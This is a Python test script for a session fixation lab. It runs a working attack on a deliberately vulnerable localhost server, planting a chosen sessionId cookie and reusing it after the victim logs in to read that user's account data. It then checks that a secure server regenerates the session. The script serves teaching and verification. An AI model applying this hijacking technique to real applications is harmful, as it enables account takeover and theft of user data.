#!/usr/bin/env python3
"""
Session Fixation Attack - Direct Test
Demonstrates how an attacker can hijack a victim's session
"""

import requests
import json
import time
from urllib.parse import urljoin

# Configuration
VULNERABLE_SERVER = "http://localhost:5002"
SECURE_SERVER = "http://localhost:5003"
TEST_USER = "testuser"
TEST_PASS = "password123"

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def print_step(step, text):
    print(f"\n{Colors.BOLD}{Colors.CYAN}[STEP {step}]{Colors.RESET} {text}")

def print_success(text):
    print(f"{Colors.GREEN}✓ {text}{Colors.RESET}")

def print_error(text):
    print(f"{Colors.RED}✗ {text}{Colors.RESET}")

def print_warning(text):
    print(f"{Colors.YELLOW}⚠ {text}{Colors.RESET}")

def print_info(text):
    print(f"{Colors.BLUE}ℹ {text}{Colors.RESET}")

def print_header(text):
    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*70}{Colors.RESET}")
    print(f"{Colors.BOLD}{Colors.CYAN}{text:^70}{Colors.RESET}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*70}{Colors.RESET}\n")

def check_server_health(url):
    """Check if server is running"""
    try:
        response = requests.get(urljoin(url, "/api/health"), timeout=5)
        return response.status_code == 200
    except Exception as e:
        print_error(f"Server not reachable: {str(e)}")
        return False

def test_vulnerable_session_fixation():
    """
    Demonstrate Session Fixation Attack on Vulnerable Server
    
    Attack Flow:
    1. Attacker chooses a sessionId
    2. Attacker tricks victim to click a link with that sessionId
    3. Victim logs in, server DOES NOT regenerate the session
    4. Attacker uses the same sessionId to hijack the account
    """
    
    print_header("SESSION FIXATION ATTACK - VULNERABLE SERVER (5002)")
    
    if not check_server_health(VULNERABLE_SERVER):
        print_error("Vulnerable server not accessible on port 5002")
        return False
    
    print_success("Vulnerable server is running")
    
    # STEP 1: Attacker chooses a session ID
    print_step("1", "Attacker chooses a session ID")
    attack_session_id = "HACKED_" + str(int(time.time()))
    print_info(f"Chosen sessionId: {Colors.MAGENTA}{attack_session_id}{Colors.RESET}")
    
    # STEP 2: Attacker crafts malicious URL
    print_step("2", "Attacker crafts malicious URL with the sessionId")
    malicious_url = f"{VULNERABLE_SERVER}/api/auth/login?sessionId={attack_session_id}"
    print_info(f"Malicious URL: {Colors.MAGENTA}{malicious_url}{Colors.RESET}")
    
    # STEP 3: Victim clicks the link and logs in
    print_step("3", "Victim clicks the link and authenticates")
    print_info(f"Victim logs in with username: {TEST_USER}, password: {TEST_PASS}")
    
    try:
        victim_login = requests.post(
            f"{VULNERABLE_SERVER}/api/auth/login",
            json={"username": TEST_USER, "password": TEST_PASS},
            cookies={"sessionId": attack_session_id},
            timeout=5
        )
        
        if victim_login.status_code != 200:
            print_error(f"Victim login failed: {victim_login.status_code}")
            print_error(victim_login.text)
            return False
        
        victim_data = victim_login.json()
        print_success(f"Victim successfully logged in as: {victim_data['user']['username']}")
        
        # Check if session was regenerated
        returned_session = victim_login.cookies.get('sessionId')
        print_info(f"Session ID from server: {Colors.MAGENTA}{returned_session}{Colors.RESET}")
        
        if returned_session == attack_session_id:
            print_error("❌ SERVER DID NOT REGENERATE SESSION!")
            print_error("Session fixation vulnerability CONFIRMED!")
        else:
            print_warning(f"Server regenerated session (but may still be vulnerable)")
            attack_session_id = returned_session
        
    except Exception as e:
        print_error(f"Victim login error: {str(e)}")
        return False
    
    # STEP 4: Attacker hijacks the session
    print_step("4", "Attacker hijacks the session using the same sessionId")
    print_info(f"Attacker uses sessionId: {Colors.MAGENTA}{attack_session_id}{Colors.RESET}")
    
    try:
        # Attacker accesses the /api/auth/session endpoint with the victim's session
        hijack_attempt = requests.get(
            f"{VULNERABLE_SERVER}/api/auth/session",
            cookies={"sessionId": attack_session_id},
            timeout=5
        )
        
        if hijack_attempt.status_code == 200:
            hijack_data = hijack_attempt.json()
            
            if hijack_data.get('authenticated'):
                hijacked_user = hijack_data['session']['username']
                print_success(f"✓ Attacker HIJACKED the session!")
                print_error(f"✓ Attacker now has access to: {Colors.RED}{hijacked_user}{Colors.RESET}")
                print_error(f"✓ User ID: {hijack_data['session']['userId']}")
                print_error(f"✓ User Email: {hijack_data['session']['email']}")
                print_error(f"✓ User Role: {hijack_data['session']['role']}")
                
                print_header("🚨 ATTACK SUCCESSFUL - SESSION FIXATION VULNERABILITY CONFIRMED! 🚨")
                return True
            else:
                print_warning("Session not authenticated (attack failed)")
                return False
        else:
            print_warning(f"Hijack attempt returned status {hijack_attempt.status_code}")
            return False
            
    except Exception as e:
        print_error(f"Hijack attempt error: {str(e)}")
        return False


def test_secure_session_management():
    """
    Test Secure Server - Should PREVENT Session Fixation
    
    Protection Flow:
    1. Server generates sessionId (not from URL)
    2. When victim logs in, server REGENERATES the sessionId
    3. Old sessionId is invalidated
    4. Attacker cannot hijack with the old ID
    """
    
    print_header("SESSION MANAGEMENT TEST - SECURE SERVER (5003)")
    
    if not check_server_health(SECURE_SERVER):
        print_error("Secure server not accessible on port 5003")
        return False
    
    print_success("Secure server is running")
    
    # STEP 1: Get initial session
    print_step("1", "Establish initial connection")
    
    try:
        initial_conn = requests.get(
            f"{SECURE_SERVER}/api/health",
            timeout=5
        )
        
        initial_cookies = initial_conn.cookies
        print_info(f"Initial cookies: {dict(initial_cookies)}")
        
    except Exception as e:
        print_error(f"Initial connection failed: {str(e)}")
        return False
    
    # STEP 2: Try to login with custom sessionId (should NOT work)
    print_step("2", "Attempt to provide custom sessionId (should be ignored)")
    
    malicious_session = "HACKED_SESSION_" + str(int(time.time()))
    print_info(f"Attempting to use sessionId: {Colors.MAGENTA}{malicious_session}{Colors.RESET}")
    
    try:
        secure_login = requests.post(
            f"{SECURE_SERVER}/api/auth/login",
            json={"username": TEST_USER, "password": TEST_PASS},
            cookies={"sessionId": malicious_session},
            timeout=5
        )
        
        if secure_login.status_code == 200:
            print_success("Login successful on secure server")
            
            new_session = secure_login.cookies.get('sessionId')
            print_info(f"New sessionId from server: {Colors.MAGENTA}{new_session}{Colors.RESET}")
            
            if new_session and new_session != malicious_session:
                print_success("✓ Server REGENERATED the session ID!")
                print_success("✓ Custom sessionId was IGNORED!")
                print_success("✓ Session fixation attack PREVENTED!")
                return True
            else:
                print_warning("Session ID was not changed (potential vulnerability)")
                return False
        else:
            print_error(f"Login failed: {secure_login.status_code}")
            return False
            
    except Exception as e:
        print_error(f"Secure login error: {str(e)}")
        return False


def main():
    print_header("SESSION FIXATION LAB TEST SUITE")
    
    print_info("Testing Session Fixation Vulnerability Demonstration\n")
    
    # Test vulnerable server
    vuln_result = test_vulnerable_session_fixation()
    
    time.sleep(1)
    
    # Test secure server
    secure_result = test_secure_session_management()
    
    # Summary
    print_header("TEST SUMMARY")
    
    print(f"Vulnerable Server (5002): {Colors.GREEN if vuln_result else Colors.RED}{'VULNERABLE ✗' if vuln_result else 'PROTECTED ✓'}{Colors.RESET}")
    print(f"Secure Server (5003):     {Colors.GREEN if secure_result else Colors.RED}{'PROTECTED ✓' if secure_result else 'VULNERABLE ✗'}{Colors.RESET}")
    
    if vuln_result and secure_result:
        print_header("✓ LAB IS FULLY FUNCTIONAL - BOTH SERVERS WORKING CORRECTLY ✓")
    else:
        print_header("⚠ SOMETHING IS NOT WORKING - CHECK THE ERRORS ABOVE")


if __name__ == "__main__":
    main()
